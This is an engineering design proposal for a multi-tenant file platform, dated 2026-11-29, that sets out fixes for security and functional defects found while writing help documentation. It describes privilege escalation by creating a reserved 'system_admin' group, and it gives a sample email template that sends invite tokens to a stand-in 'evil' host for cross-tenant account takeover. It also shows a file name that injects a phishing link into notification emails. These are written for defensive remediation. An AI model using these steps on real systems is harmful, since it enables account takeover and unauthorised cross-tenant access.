# Closing the gaps found by the help-documentation review

Status: **proposal for review**, 2026-11-29. Nothing here is implemented yet.

Writing end-user help for the Dashboard and the administration pages (frontend
`docs/close-help-coverage-gaps`, b8fd918) meant reading each page's code and the
services behind it. That turned up defects in eight repositories. This document
proposes a fix for each, in the order agreed: **security first, then functional
problems** (folder automation and the rest).

Every item below was confirmed by reading code; file:line references are to the
default branch of each repo on 2026-11-29. "Verified" means reproduced on the dev
stack; everything else is a code trace. Nothing was checked against production.

Branch for the security work: `fix/security-gaps`, cut in ldap_manager (this
repo). The same branch name is used in each other repo a fix touches.

Effort: S = under a day, M = a few days, L = a week or more.

---

## Part 1 — Security

### Summary

| # | Issue | Where | Severity | Effort |
|---|---|---|---|---|
| S1 | A tenant admin can make themselves `system_admin`: erase without `erasure_admins`, other tenants' audit logs, lasting reserved grants | ldap_manager, http_bridge, audit_service, share | **Critical — verified on dev** | M |
| S2 | "Re-send invite" sends a set-password link to any account, and a tenant's own email template can steal it: cross-tenant account takeover | ldap_manager | **Critical** (code trace) | S |
| S11 | http_bridge Basic sign-in merges a user's roles from all their tenants | http_bridge | **High — verified on dev** | S |
| S12 | Every Python door turns `administrators` into `system_admin` | 8 Python services | Medium (latent) | S |
| S3 | Any member can call `/v1/storage` and `/v1/sync` | http_bridge | Medium | S |
| S4 | Event-notification emails insert file names into HTML unescaped | folder_actions | Medium | S |
| S5 | `auto_disable` reports "disabled" but does nothing, and would hit the wrong person | audit_service, frontend | Medium | S now, L later |
| S6 | Security rules saved from the form with a field on "any" never fire | audit_service, frontend | Medium | S |
| S7 | Testing a sequence rule against history always shows 0 | audit_service | Low | S |
| S8 | Audit search times are read as UTC, so results are offset | frontend, audit_service | Low | S |
| S9 | The Events tab writes an audit entry every 5 seconds | audit_service, frontend | Low | S–M |
| S10 | Public video links rank as low risk on Shared outside | share_service, frontend | Low | S |

### S1 — Reserved role names can be created in a tenant

**Finding.** `routers/admin_roles.py` `create_role` (line 80) checks no name.
`SYSTEM_ROLES = {"file_services"}` (line 46), and `reject_system_roles` runs on
assign, remove and delete, never on create. So a tenant administrator can create
a group `system_admin` (or `tenant_admin`, `erasure_admin`) under their own tenant
OU and add themselves.

The core honours `system_admin` as break-glass: it bypasses the `erasure_admins`
gate. The C1 fix of 2026-11-02 (http_bridge `refuseReservedRole`, 1.9.70)
refuses these names only on the **bridge's** role API, which writes the core's
`user_roles`. LDAP group names reach the core by a different road: the doors read
the user's groups from LDAP and pass them as roles.

Related: `tenant_access.py:90` appends `system_admin` to the role list of every
`administrators` member. Whether that is itself a grant depends on who consumes
that list. It must be understood before anything is changed.

**Verified on dev (2026-11-29).** Test user `testuser`, tenant `default`, signed in
as an ordinary tenant admin:

1. **Before:** no `system_admin`; ERASE and CULL_VERSIONS false; another tenant's
   audit log and `/v1/security/queue` returned 403.
2. `POST /v1/admin/roles {"name":"system_admin"}` returned 201; adding testuser
   returned 204.
3. After signing in again, the bearer token carried `system_admin` for `default`.
   A token **refresh** picks it up too, with no second factor.
4. **Result:**
   - ERASE was allowed without `erasure_admins` (a scratch file was erased, 202;
     the old token got 403).
   - The bridge's C1 guard let the caller through, so `PUT
     /v1/roles/erasure_admin/users/testuser` wrote `erasure_admin` into the
     core's `user_roles`. That grant **survives deleting the LDAP group**.
   - **Cross-tenant:** audit_service returned 200 for the audit logs of `someco`
     and `acme` (tenants testuser is not in), for the deployment security queue,
     and for other tenants' rules. Only row counts were looked at.
5. **Cleanup confirmed:** grant revoked, group deleted, no reserved-name groups
   left under `ou=tenants`, all probe sessions signed out. Left on dev: the
   erased scratch file's erasure record.

**Why it works.**
- **ldap_manager** checks only the name's length (`admin_roles.py:79-87`).
- **http_bridge bearer path:** `mintJwt` takes roles from `getRolesByTenant`
  (`ldap_authenticator.cpp:595-656`), which copies every group name verbatim. The
  `system_*` strip added earlier lives only in the Basic path
  (`extractRolesFromGroups`, :688-715).
- **Core:** `acl_manager.cpp:183` grants `system_admin` before the erasure gate.
- **audit_service:** `auth.py:190-205` `has_audit_read` checks `system_admin`
  across **all** the caller's tenants and accepts `tenant=None`. That is where it
  crosses tenants.
- **share_service:** `ERASURE_ROLES` includes `system_admin` (`api.py:270`), so
  audience erase is open too.
- **Not affected:** webdav_bridge and the bridge's Basic path (both strip
  `system_*`), and admin_master_control (reads only `ou=system`).

**Proposed fix.**
1. **One reserved-name rule, shared by every service.** Refuse the `system_`
   prefix, plus `tenant_admin`, `erasure_admin`, `accountability_reader` and
   `file_services`. Normalise before comparing (trim, collapse spaces, casefold,
   as LDAP's caseIgnoreMatch does).
   - Python: `is_reserved_role_name()` in `tenant_access.py`, with the copies
     kept byte-identical by the existing test.
   - C++: `stripReservedDirectoryRoles()` in `include/tenant_role_policy.h`. The
     bridge's `refuseReservedRole` takes its core-only names from it, plus its
     existing `administrators` / `erasure_admins` extras.
2. **ldap_manager:** `create_role` refuses reserved names (400, before the audit
   write-ahead). `add_member`, set-roles and invite refuse them too, so any group
   that already exists can no longer gain members. Role names are restricted to
   `^[A-Za-z0-9][A-Za-z0-9 _.-]{0,63}$`. `administrators` and `erasure_admins`
   stay administrable (the 2026-10-20 erasure policy).
3. **http_bridge:** strip reserved names in `getRolesByTenant`, so they are never
   minted, and in `identityFromClaims`, so tokens **already issued** stop working
   the moment this deploys.
4. **audit_service:** `has_audit_read` stops honouring `system_admin` from tenant
   tokens. It may honour it only from that tenant's roles and never when
   `tenant=None`. Cross-tenant reads come only from `deployment_read_roles`.
5. **share_service:** drop `system_admin` from `ERASURE_ROLES`.
6. **Check production before deploying** (read-only scripts in
   `design_documents/security_checks/`, both checked on dev):
   - `reserved_groups_ldap.sh` lists any reserved-name group under `ou=tenants`,
     with its members and who created it when.
   - `reserved_roles_check.sql` lists reserved rows in every tenant's
     `user_roles`, and reserved-name role creations or assignments in the audit
     logs. It runs in a READ ONLY transaction.

   Any hit is an **incident**: delete the group and the rows, revoke that user's
   sessions, and review what they erased and which audit logs they read.

**Tests:** ldap_manager refuses each reserved name in any case or spacing on
create and add-member, with no audit write and no LDAP write. Bridge tests cover
the strip helper, a hand-signed token carrying `system_admin`, and an e2e that
plants the group with ldapadd and checks that whoami lacks it and ERASE is
false. audit_service: `{"a":["system_admin"]}` asking about tenant `b`, or
about no tenant, is refused.

**Risk:** a real operator `system_admin` group inside a tenant OU would stop
working. The LDAP check shows whether any exists.

### S2 — Re-send invite is a password-set link for any account

**Finding.** `routers/admin_users.py` `reinvite` calls only `get_user`. It mails
a working set-password token to any account that exists anywhere, including
people who already have a password and people outside this tenant. Its 404
versus 204 answers reveal whether an address has an account. The email also
reads "An account has been created for you … Roles granted: —". That breaks two
rules the invite flow was built on: never offer a password operation on an
account that already has one, and never reveal whether an account exists.

**It escalates to cross-tenant account takeover** (code trace, not reproduced).
The token lasts 72 hours (`INVITE_TTL_HOURS`), and `invite_accept` sets the
password with no proof of the old one. Tenant email templates accept any HTML:
`templates.validate` checks only placeholder names, and values are escaped but
can still sit inside an attribute. So a tenant admin can:
1. save an invitation template containing
   `<a href="https://evil/?l={{invite_link}}">`;
2. press **Re-send invite** for another tenant's administrator, or the platform
   owner;
3. receive the token when the victim clicks, and set the victim's password.

Only 2FA required by the signed-in tenant stops it, and the Basic sign-in paths
of the Python doors skip 2FA.

**Proposed fix.**
- **Scope:** only a member of the **caller's** tenant (`_member_or_404`, so a
  non-member and a missing account look the same) who has **no password yet**
  (the pending-invite state). Anything else sends nothing.
- **Rate limit:** per (tenant, uid).
- **Existing passwords:** for a member who has one, the admin is pointed at the
  user-initiated reset flow instead.
- **Templates:** `templates.validate` allows a token-carrying placeholder
  (`invite_link`, `reset_link`) only in the exact form `href="{{invite_link}}"`.
  Re-validate every stored template on deploy and list any that fail.
- **Audit:** record every outcome, including the ones that send nothing.

**Tests:** a non-member gets 404, the same as a missing account; a member with
a password gets no email; a pending member gets one; the rate limit holds; a
template that wraps `{{invite_link}}` in another URL is refused.

### S11 — Basic sign-in merges roles from every tenant

**Verified on dev.** `collectTenantGroupRoles` (`ldap_authenticator.cpp:717-880`)
searches all of `ou=tenants`, and `authenticateBasic` sets
`out.roles = info.roles` (`http_server.cpp:1970`). Only membership of the
requested tenant is checked. Dev: testuser's Basic whoami with `X-Tenant:
filenginetest` returned `contributors`, `share_external` and `share_public`,
roles testuser holds only in `default`. So anyone who is an administrator or in
`erasure_admins` in tenant A, and an ordinary member of tenant B, is
`tenant_admin` / `erasure_admin` in B over Basic. This is the bug class fixed
for the bearer path in 1.9.17, never fixed in this door.

**Fix:** `out.roles` comes from the stripped `getRolesByTenant(user)[tenant]`,
and empty means not a member. **Test:** Basic whoami for filenginetest must not
show `contributors`. **Risk:** API and CLI users who relied on the merged list
lose roles they should never have had.

### S12 — Python doors turn `administrators` into `system_admin`

`tenant_access.py:90-91`, byte-identical in 8 services, appends `system_admin`
for every `administrators` member. csai, discussion, difference, folder_actions
and MCP pass that list to the core on their Basic and key:secret paths, so every
tenant admin signing in there is break-glass in the core. Measured on dev: Basic
whoami on csai and discussion returns `system_admin` with no reserved group in
place. It is **latent**: none of those doors exposes erase or cull today.

**Fix:** map `administrators` to `tenant_admin`, and strip reserved names in
`scope_claims_to_tenant`. Do the same in share `ldap_roles.py` and folder_actions
`directory.py`. **Risk:** watch for PermissionDenied after the change; only the
destroy permissions differ.

### S3 — Storage and sync endpoints have no admin check

**Finding.** In http_bridge, `storageUsage` and `triggerSync`
(`http_server.cpp:1650-1670`, routed at :524) never call `requireTenantAdmin`
(:1491). Any signed-in member can call both. The core checks only the bridge's
own service capability.

**Proposed fix.** Add `requireTenantAdmin` to both now (S). The functional
redesign of both is F3 and F4.

### S4 — Notification emails can carry injected HTML

**Finding.** folder_actions `plugins/notify.py:182-189` replaces placeholders in
`body_html` with raw values. The built-in default body (:199-206) does the same.
The core accepts any non-empty file name, so a file named
`<a href="https://evil">Sign in again</a>.pdf` puts a working link into an email
sent from the platform's trusted address: a phishing vector. Replacement is also
sequential, so a value containing `{link}` is expanded again, and a CR/LF in a
name reaches the Subject header. Extracted values (`extraction_rules.py`) go
through the same path. They come from an LLM reading the document, so an
attacker controls them too.

**Proposed fix.** One regex pass for all placeholders, which also stops the
re-expansion. HTML-escape values (quotes included) in `body_html` only. Leave the
plain-text body as typed. Strip CR, LF and control characters from the subject,
mirroring ldap_manager's `render_subject`. Escape the `<pre>` fallback properly.
Fix the menu path in the help string at :85 too.

### S5 — `auto_disable` is not enforced, and would hit the wrong person

**Finding.** audit_service `engine.main()` wires no enforcer
(`engine.py:288-290`). The default `disable()` only logs, yet `_fire` records
`action_taken="disabled"`. Worse, if it worked:
- it disables the actor of the *last event*, even for rules grouped by source
  address or tenant, which picks an arbitrary user;
- for brute-force rules the actor is the *victim*, so an attacker could lock
  anyone out;
- global rules pass `tenant=None`.

There is no internal "suspend" endpoint, and live sessions survive role removal
for up to the token TTL (3600 s).

**Proposed fix, in two steps:**
- **Now (S) — make it honest.** The engine records `disable_unavailable` when
  no enforcer is wired. The rules API reports `capabilities.auto_disable=false`
  and refuses new auto_disable rules. The UI hides the option and marks existing
  ones "not enforced". The rule validator refuses `auto_disable` unless
  `group_by=actor`, `scope=tenant` and the rule is not an auth-denied rule.
- **Later (L) — real enforcement.** An ldap_manager `POST
  /internal/users/{uid}/suspend` that shares `remove_user`'s core (audited, with
  the last-admin guard, removed roles stored for restore). Plus a per-user
  revocation epoch in Redis that every door checks, so live sessions die too.
  This also gives "sign out everywhere".

**Decision needed:** confirm "honest now, enforce later", or ask for enforcement
in this round.

### S6 — Rules from the form with "any" never fire

**Finding.** `SecurityRulesPanel.vue:149-155` sends `''` for action, outcome and
then-action when they are left on "any". `Rule.from_dict` keeps `''`
(`rules.py:138-140`). A blank then-action makes the rule a sequence rule waiting
for action `''`, and a blank action or outcome matches nothing
(`matches_primary`, :124). Validate hides it: the query treats `''` as no filter,
so it looks at events and reports 0. Any rule saved from the form with a field
left on "any" has been silently dead.

**Proposed fix.** Normalise `''` to `null` in `Rule.__post_init__`, and validate
that the numeric fields are integers of at least 1. `put_rule` stores the
normalised rule, not the raw body. The client sends `null` too. A one-off
normalisation updates the stored JSON. **Before applying it, list the affected
rules per tenant:** once fixed they start raising incidents, and the tenants
should know why.

### S7 — Validate shows 0 for every sequence rule

**Finding.** `validate_rule` (`api.py:468`) filters the replay by the rule's
first action and outcome. The second event of a sequence (for example the
`login_success` after failed logins in the built-in `credential_guess`) is never
fetched, so it always validates to 0. The replay also takes the **oldest** 5,000
rows (`queries.py:100-107`) while the page says "recent".

**Proposed fix.** Replay the newest N in time order. For sequence rules, fetch
both actions with no outcome filter. Report the span replayed ("over N events
from X to Y").

### S8 — Audit search time window is offset

**Finding.** `AuditPanel.vue:43-44` sends the browser's local `datetime-local`
value with no zone, and the database session is UTC (`db.py:30`). Results are
shifted by the browser's UTC offset. The `to` bound also drops its last minute.

**Proposed fix.** Send ISO 8601 with the offset. Make `to` the end of its
minute. On the server, return 400 for unparseable values and treat a value with
no zone as UTC, documented.

### S9 — The live feed floods the audit log with its own reads

**Finding.** `EventsPanel.vue` polls every 5 s, and each poll writes an
`audit_read` row (`api.py:213`): 720 rows an hour per open tab, written into the
log being watched.

**Proposed fix.** Feed polls are flagged. The first feed read is audited; later
ones within 10 minutes are counted into one `audit_read` row with
`{kind: live_feed, polls: n}`. The feed excludes `audit_read` rows on the server.
Searches and exports stay fully audited.

### S10 — Public video links rank as low risk

**Finding.** share_service `links.py:486-491` orders the admin list by depth,
then recipient count. A video link open to "anyone with the link" has 0
recipients and sinks to the bottom. The page doesn't show the access mode.

**Proposed fix.** Exposure first: open video links, then claimed ones, then
everything else by the current order. Show "Anyone with the link" or "Anyone with
an email" in the Recipients cell. This is folded into F7 for implementation.

### Security sequencing

0. Run the two read-only checks on production (S1 step 6). Any hit becomes an
   incident before anything else.
1. **S1, S2, S11, S3**: one release. http_bridge (it closes already-issued
   tokens at verify time), audit_service, share_service and ldap_manager go out
   together.
2. **S12** across the 8 Python services: the strip first, then the
   `administrators` mapping.
3. **S4**, **S6**, **S7**, **S5-now**: one release (folder_actions,
   audit_service, frontend). Run S6's affected-rules listing first.
4. **S8**, **S9**, **S10**: with the functional work.
5. **S5-later**: planned separately.

Also seen, low: the bridge's `checkPerm` accepts `?roles=`, so any user can ask
what a given role list would be allowed. It answers questions and grants nothing.

---

## Part 2 — Functional problems

### Summary

| # | Issue | Where | Effort |
|---|---|---|---|
| F1 | Saving a classifier set gives it a new id and breaks the folder actions that use it | folder_actions, frontend | M |
| F2 | Provisioned classifier sets are created empty (not run, inferred from code) | folder_actions, commercial_provisioning | S |
| F3 | **Trigger sync** does nothing | core, bridge, frontend, clients | S (remove) |
| F4 | **Storage usage** shows the server disk and can invent figures | core, bridge, frontend | M |
| F5 | Email template editor shows wrong placeholders; test sends the saved version | ldap_manager, frontend | S |
| F6 | "Access granted" email links to a tokenless Set-password page | ldap_manager | S |
| F7 | Shared outside: video links shown as "File", wrong link, wrong revoke-all count | share_service, frontend | M |
| F8 | One link state has three names | frontend | S |
| F9 | Dashboard shows raw `share_link_locked` | frontend | S |
| F10 | Dashboard Refresh skips Reviews and Sharing | frontend | S |
| F11 | "Request changes" shows as "rejected" | frontend, discussion | S–M |
| F12 | "Requested by you" grows forever | discussion, frontend | S |
| F13 | Erase dialog says "file" for folders; status never updates | frontend, http_bridge | M |
| F14 | A switched-off security rule vanishes; reset of built-ins is a 404 | audit_service, frontend | S–M |
| F15 | Audit entries show uids, never names | frontend | S–M |
| F16 | Clicking a source-address incident filters by the wrong thing | audit_service, frontend | S–M |
| F17 | Help text wrong in four places on share and video links | frontend | S |

### F1 — Classifier set save changes its id

`classifier_api.py:131-156` `update_set` deletes the set and recreates it, with
no `managed_by`. Each step commits separately, so a failure part-way loses the
set. Deleting also nulls sorter routes (FK `ON DELETE SET NULL`). Bindings keep
the old id and fail with `classifier_set_missing`.

**Fix.** Update in place in one transaction: lock the row, bump a new `revision`
column, replace the classifiers and terms, keep the id, `managed_by` and
`created_by`. The client sends the revision it loaded, and a mismatch gets 409
("someone else saved this set; reload"). Drop the "set id changed" notice and the
help callout.

**Repair (read-only first).** Per tenant, list bindings whose
`config->>'classifier_set_id'` no longer exists, with their failed-run counts
and the same-name newest set as the candidate successor. An administrator
confirms each re-point (names are not unique), applied through the binding PUT
so validation runs. Sorter routes are re-PUT too. The reconcile sweep then
re-runs the files whose runs failed.

### F2 — Provisioning drops classifiers

`commercial_provisioning/.../orchestrators.py:38` posts `{name, managed_by,
classifiers}`, but `SetCreate` accepts only `name` and `managed_by`, so the
classifiers are dropped. Re-provisioning would create a duplicate. **Fix:**
accept `classifiers` on create; make provisioning update by `managed_by` instead
of re-creating. Confirm with a run on dev first.

### F3 — Trigger sync

The core RPC is a stub (`grpc_service.cpp:2754-2772`). The sync loop already runs
every 60 s for all tenants, and implementing the button would let any tenant
cause bucket scans for every tenant. **Recommendation: remove it** from the UI,
the bridge route (410) and the RPC (`UNIMPLEMENTED`), and update the CLI and
client wrappers. Sync health already lives in core metrics, for operators.
**Decision needed:** remove (recommended) or implement.

### F4 — Storage usage

The page shows the cache disk, shared by every tenant (`storage_tracker.cpp`
statvfs). With no tracker the core invents 1 GB / 50%. **Fix:** a new core RPC
`GetTenantStorage` for the caller's own tenant. It reports logical bytes, files
and versions as **Active / In the bin / Previews & renditions**, computed the
same way as the console's usage accounting (`STORAGE_SQL`) so the two always
agree, and cached for about 5 minutes. The bridge serves it behind
`requireTenantAdmin`. The page shows three figures and no "Available", since
tenants have no quota. The fake fallback is removed. Host disk remains a metric
for operators.

### F5 — Email template editor

The server already knows each template's allowed placeholders
(`templates.py:44-52`). **Fix:** return them with each template and build the
hint from them. Complete the sample data (code, sender, sent_at). **Send test to
me** sends the current draft after validating it.

### F6 — "Access granted" link

`_notify_access_granted` sets `app_link` to `INVITE_LINK_BASE` (a tokenless
`/invite` URL), so existing users added to a workspace land on "This link is
missing its token". **Fix:** link to the tenant's own sign-in address
(`https://<tenant>.<base>/`), from the tenant's registry entry. Add a test that
the link is never the invite base.

### F7 — Shared outside

- **Video links:** `kindLabel()` and `browseTo()` don't handle kind 3, so videos
  show as "File" and open as a folder. Fix both.
- **Risk order:** as S10.
- **Revoke all:** the button counts on-screen rows, but the server revokes every
  live link of that creator. The server returns `creator_live_total` (ignoring
  other filters and the 500-row cap). The button and the confirmation say it:
  "This revokes all 37 live links X created — including 12 your filters are
  hiding." The button is hidden for Revoked/Expired views and when the total is
  0. Per-row Revoke shows only on links that can still be used.

### F8 — Link status wording

"Locked out", "Blocked" and "Locked" all describe one state, and the admin badge
prints raw words (`exhausted`, `blocked`). **Fix:** one `shareStatus.ts` map used
everywhere: Active / Expired / Revoked / Used up / **Locked** / Not working.

### F9 — Unlabelled notification kind

Only `share_link_locked` is missing from `KIND_LABELS`. **Fix:** label it ("⚠
Someone may be guessing codes"). Move the map into a typed module, and add a test
that reads discussion's `KINDS` list and fails on any unlabelled kind.

### F10 — Dashboard Refresh

Reviews and Sharing load once. **Fix:** both reload on **Refresh**. Reviews also
reload on the 30 s poll; Sharing at most every 2–5 minutes, because it runs a
permission check per link.

### F11 — "Request changes"

The UI calls `/reject`. It stores `rejected` / `changes`, shows "rejected
changes", and notifies "Review rejected". **Fix, no data change:** one
`reviewStatus.ts` label map ("Changes requested"), plus an additive notification
kind `review_changes_requested` (CHECK widened). The `review.rejected` event that
folder_actions listens for is unchanged.

### F12 — "Requested by you"

**Fix:** `limit` (default 50) and a "finished within N days" filter (default 14)
on `list_for`. "Show finished" toggle; "showing first N" note.

### F13 — Erase dialog and status

- **Folder wording:** for a folder, say it erases everything inside it.
- **Code comment:** fix the misleading comment at `FileBrowserView.vue:846`.
- **Status that never updates:** poll erasure status every 5 s for up to about 3
  minutes until complete. For folders, use the per-item `erasure_ids` the bridge
  already returns, or better a bridge aggregate. On timeout, say the erasure
  continues in the background.

### F14 — Disabled rules

**Fix:** list disabled rules greyed out with a working toggle. The button reads
"Reset to built-in" for overrides, "Delete" for custom rules, and is hidden for
untouched built-ins (API answers 409, not 404).

### F15 — Names in the audit log

**Fix:** resolve file and folder names in the browser with the viewer's own
permissions (bridge stat, cached, about 6 at a time). Unavailable items show "(no
longer available)". audit_service must not resolve names itself: a service
identity could show more than the viewer may see.

### F16 — Incident click-through

**Fix:** add a `source_addr` filter to the audit query. The incident click passes
the rule's grouping field and value with the rule's time window.

### F17 — Help corrections

- **`share-links.md`:**
  - Lockout: 5 wrong codes lock one address for 15 minutes. The whole link locks
    after 15 wrong codes, or 3 locked addresses, within an hour.
  - A use is spent when the session opens, even with no download.
  - The section headed "three shapes" lists four.
- **`media-links.md`:** "Video watched" is never raised for public links.

Plus the help lines that change with S5, S7, F1, F3, F4, F5, F10, F13 and F14.

### Functional sequencing

1. **Folder automation:** F1 (with repair), F2.
2. **Admin pages:** F3, F4, F5, F6, F7 (+ S10), F14, F15, F16.
3. **Dashboard and sharing wording:** F8, F9, F10, F11, F12, F13, F17.

---

## Decisions (2026-11-29)

1. **S5:** enforce in this round (suspend endpoint + per-user session revocation).
2. **F3:** remove Trigger sync.
3. **F8:** "Locked" is the single word.
4. **S1 step 6:** production checked read-only on 2026-11-29: **clean**. No
   reserved-name groups under `ou=tenants`; `user_roles` empty in all five
   tenants; every role creation/assignment in the retained audit log (since
   2026-09-13) uses ordinary names.
5. **S6:** just ship.

Release: phase 1 = S1, S2, S3, S4, S6, S7, S8, S9, S10, S11, S12, F6;
phase 2 = S5 enforcement. Merge and deploy each once unit and E2E tests pass.

---

## Phase 2 — S5 auto_disable enforcement: the contract

Decided 2026-11-29: enforce (not merely make honest). One contract, four
implementers; every name below is binding.

### 1. Suspend — ldap_manager

`POST /internal/users/suspend`, header `X-Internal-Auth` = setting
`SUSPEND_INTERNAL_SECRET` (env), falling back to `mfa_internal_secret` (the
pattern `tenant_onboarding.require_internal` uses). 404 when neither is set.

Body: `{"uid": str, "tenant": str, "reason": str, "incident_id": str|null}`.
`uid` may be the uid or the mail (resolved like every other lookup).

- **Not a member** of `tenant` (no role there, or no such account) →
  `200 {"suspended": false, "reason": "not_a_member"}`. Idempotent.
- **Refused** → `409 {"detail": {"code": ...}}` with code `service_principal`
  (an account under the service OU, a `svc-*` uid, a configured service
  principal, or a holder of `file_services`) or `last_administrator`.
- **Otherwise** → `200 {"suspended": true, "uid", "tenant", "removed_roles": [...]}`
  after, in this order:
  1. audit write-ahead (`category="user"`, `action="user_suspend"`, actor
     `"system:audit-rules"`, detail `{reason, incident_id, roles}`), fail-closed
     (503 if the audit emit fails, like every other privilege change);
  2. remove every role the user holds in `tenant` (the `remove_user` core);
  3. purge the tenant's WebDAV/MCP/API credentials (`_purge_tenant_credentials`);
  4. revoke the user's OAuth grants / refresh tokens for `tenant`;
  5. delete `webdav:session:{tenant}:{uid}` (every spelling) and any WebDAV
     role-cache entry for the user in that tenant;
  6. write the **revocation epoch** (below) for the uid AND the mail.

### 2. The revocation epoch — every door

Redis (the shared broker), key **`auth:revoked_user:{tenant}:{subject}`**:
`tenant` and `subject` lower-cased and trimmed; value = integer Unix seconds
when the suspension happened; TTL = `AUTH_USER_REVOCATION_TTL_SECONDS`
(default 2592000, 30 days — longer than any session or refresh lifetime).

A bridge JWT presented for a request **acting in tenant T** is refused (401,
`session revoked`) when `auth:revoked_user:{T}:{sub}` exists and the token's
`iat` <= that value. A token with no `iat` is refused whenever the key exists.
Redis unreachable → the same policy as the jti denylist (fail closed unless
`AUTH_REVOCATION_FAIL_OPEN=true`); cached like the jti check
(`AUTH_REVOCATION_CACHE_TTL_SECONDS`, default 5).

Implemented in http_bridge (`token_denylist.h` alongside the jti check, for
every bearer path incl. refresh), and in the Python `token_revocation.py`
(`RevocationChecker.permits_user(tenant, subject, iat) -> bool`, copied
byte-identical to every service that has the module; csai's variant gets the
same function), called wherever `permits(jti)` is called today.

### 3. The enforcer — audit_service

`LdapManagerEnforcer(url, secret, timeout=5)` in `audit_service/enforcer.py`,
wired in `engine.main()` when `AUDIT_ENFORCER_URL` and `AUDIT_ENFORCER_SECRET`
are set. The incident's `action_taken` is one of `disabled`,
`disable_refused` (409), `disable_failed` (any other error or timeout),
`disable_unavailable` (no enforcer configured), `would_disable` (dry_run).
The subject is the incident's **group key** (the actor), never the actor of
the last event.

Rule validation: `response="auto_disable"` requires `group_by="actor"`,
`scope="tenant"`, and is refused for `category="auth"` with
`outcome="denied"` (the actor there is the victim of a guessing attack). A
stored rule that breaks this is skipped and logged, never enforced.
`GET /v1/security/rules` returns `capabilities: {"auto_disable": bool}`.

### 4. Frontend

The rules form offers **auto_disable** only when `capabilities.auto_disable`
is true, and explains the constraints. Incidents show the outcome in words.
The help (`admin-security.md`) says what it does and how to undo it:
re-invite the person, then re-grant their roles. `removed_roles` is recorded
in the incident.
